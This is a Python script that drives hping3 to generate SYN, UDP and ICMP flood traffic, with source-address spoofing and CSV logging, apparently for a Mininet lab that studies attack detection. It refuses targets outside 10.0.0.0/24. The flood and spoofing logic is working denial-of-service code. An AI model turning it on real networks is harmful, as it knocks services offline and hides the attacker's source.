"""Attack traffic for the lab, built on hping3. Runs inside Mininet hosts only.

    python3 traffic/attacks.py syn  --target 10.0.0.100 --rate 1000 --duration 30
    python3 traffic/attacks.py udp  --target 10.0.0.101 --rate 2000 --duration 30
    python3 traffic/attacks.py icmp --target 10.0.0.100 --rate 2000 --duration 30

    --spoof random      a random fake source address on every packet
    --spoof 10.0.0.250  one fixed fake source address
    --size N            payload bytes (defaults: syn 0, udp 512, icmp 1000)
    --log FILE          append one CSV row describing the attack

Packets are paced at --rate per second instead of hping3's --flood, which
would max out a CPU core and make runs impossible to repeat. Targets outside
the lab network (10.0.0.0/24) are refused.
"""
import argparse
import csv
import ipaddress
import re
import signal
import socket
import subprocess
import sys
import time
from pathlib import Path

LAB_NETWORK = ipaddress.ip_network("10.0.0.0/24")
KIND_FLAGS = {"syn": ["-S"], "udp": ["--udp"], "icmp": ["--icmp"]}
DEFAULT_PORT = {"syn": 80, "udp": 9000, "icmp": None}
DEFAULT_SIZE = {"syn": 0, "udp": 512, "icmp": 1000}
LOG_COLUMNS = ["start", "end", "attacker_ip", "kind", "target", "spoof",
               "rate_requested", "packets_sent", "rate_achieved"]


def hping3_command(kind, target, rate, port=None, size=0, spoof=None):
    interval_us = max(1, round(1_000_000 / rate))
    cmd = ["hping3", *KIND_FLAGS[kind], "-i", f"u{interval_us}", "-q"]
    if port is not None:
        cmd += ["-p", str(port)]
    if size:
        cmd += ["-d", str(size)]
    if spoof == "random":
        cmd.append("--rand-source")
    elif spoof:
        cmd += ["-a", spoof]
    return cmd + [target]


def run_attack(cmd, duration):
    """Run hping3 for `duration` seconds. Returns (start, end, packets sent)."""
    start = time.time()
    proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
    try:
        proc.wait(timeout=duration)  # returns early only if hping3 fails
    except subprocess.TimeoutExpired:
        proc.send_signal(signal.SIGINT)  # like Ctrl+C: hping3 prints its totals
    output, _ = proc.communicate(timeout=10)
    end = time.time()
    match = re.search(r"(\d+) packets transmitted", output)
    if match is None:
        raise RuntimeError(f"hping3 did not run as expected:\n{output.strip()}")
    return start, end, int(match.group(1))


def source_ip(target):
    """The address this host uses to reach the target (no packet is sent)."""
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
        sock.connect((target, 9))
        return sock.getsockname()[0]


def append_log(path, row):
    path = Path(path)
    path.parent.mkdir(parents=True, exist_ok=True)
    is_new = not path.exists()
    with path.open("a", newline="") as f:
        writer = csv.writer(f)
        if is_new:
            writer.writerow(LOG_COLUMNS)
        writer.writerow(row)


def main():
    parser = argparse.ArgumentParser(description=__doc__,
                                     formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("kind", choices=list(KIND_FLAGS))
    parser.add_argument("--target", required=True, help="victim address inside 10.0.0.0/24")
    parser.add_argument("--rate", type=float, required=True, help="packets per second")
    parser.add_argument("--duration", type=float, required=True, help="seconds to run")
    parser.add_argument("--port", type=int, help="default: 80 for syn, 9000 for udp")
    parser.add_argument("--size", type=int, help="payload bytes")
    parser.add_argument("--spoof", help="'random', or one fixed fake source address")
    parser.add_argument("--log", help="CSV file to append one row to")
    args = parser.parse_args()

    if ipaddress.ip_address(args.target) not in LAB_NETWORK:
        sys.exit(f"refusing to attack {args.target}: it is outside the lab network {LAB_NETWORK}")
    port = args.port if args.port is not None else DEFAULT_PORT[args.kind]
    size = args.size if args.size is not None else DEFAULT_SIZE[args.kind]
    cmd = hping3_command(args.kind, args.target, args.rate, port, size, args.spoof)

    start, end, sent = run_attack(cmd, args.duration)
    achieved = sent / (end - start)
    print(f"{args.kind} flood on {args.target}: {sent} packets in {end - start:.1f} s "
          f"({achieved:.0f} per second)", flush=True)
    if args.log:
        append_log(args.log, [f"{start:.3f}", f"{end:.3f}", source_ip(args.target), args.kind,
                              args.target, args.spoof or "", args.rate, sent, f"{achieved:.0f}"])


if __name__ == "__main__":
    main()
